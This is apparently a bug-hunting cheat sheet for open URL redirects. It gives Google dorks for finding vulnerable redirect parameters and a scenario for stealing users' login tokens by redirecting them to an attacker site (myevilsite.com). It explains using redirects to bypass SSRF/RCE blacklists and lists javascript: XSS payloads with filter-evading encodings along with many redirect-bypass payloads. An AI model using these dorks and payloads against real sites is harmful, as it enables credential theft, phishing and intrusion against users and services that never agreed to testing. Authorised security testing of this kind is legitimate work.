1. Use google dork to get target which has below
    inurl:go
    inurl:return
    inurl:r_url
    inurl:returnUrl
    inurl:returnUri
    inurl:locationUrl
    inurl:goTo
    inurl:return_url

Using the open url redirect

By this time we would of found atleast one open url redirect, and if not, get back to hunting! ;) So once we do actually have a valid bug, what can we do? Below are the most common things I will try with an open url redirect:

    Grab tokens via mis-configured apps/login flows

    Imagine the following scenario. When logging into redacted.com you notice in the url returnto=/supersecure, and after successfully logging in, the website redirects to /supersecure?token=39e9334a with your login token, and then to the main website. So this means if we set it to returnto=//myevilsite.com and send our victim the login url, if the website was vulnerable upon the user successfully logging in, the user will be redirected to our site which enables the attacker to steal their login token.
    Bypassing blacklists for SSRF/RCE

    Some websites will blacklist some requests to only allow requests to theirsite.com. Armed with an open redirect on their domain, depending on their framework and how they handle redirects, you can sometimes bypass their blacklsit and achieve SSRF or RCE (depending on the circumstances)
    XSS via javascript:alert(0)

    This does not work everytime and is dependent on how they are redirecting. If it's a 302 redirect then it will not work, but if they are redirecting via javascript then it will work.

    <script>
    top.location.href='reflectedhere';
    </script>


Double encoding

https://example.com/login?return=https%3A%2F%2Fmysite.com%2F
https://example.com/login?return=https%3A%2F%2Fexample.com%2F%3Freturnurl%3D%2F%2Fmysite.com%2F

Useful payloads

\/yoururl.com
 \/\/yoururl.com
\\yoururl.com
//yoururl.com
//theirsite@yoursite.com
https://yoursite?c=.theirsite.com/
https://yoursite.com#.theirsite.com/
https://yoursite.com\.thersite.com/
//%2F/yoursite.com
////yoursite.com
https://theirsite.computer/ (if they just check for *theirsite.com*, .computer is a valid tld!)
https://theirsite.com.mysite.com (Treat their domain as subdomain to yours)
 /%0D/yoursite.com (Also try %09, %00, %0a, %07)
  java%0d%0ascript%0d%0a:alert(0), j%0d%0aava%0d%0aas%0d%0acrip%0d%0at%0d%0a:confirm`0` ,java%07script:prompt`0` ,java%09scrip%07t:prompt`0`
/%2F/yoururl.com
/%5Cyoururl.com

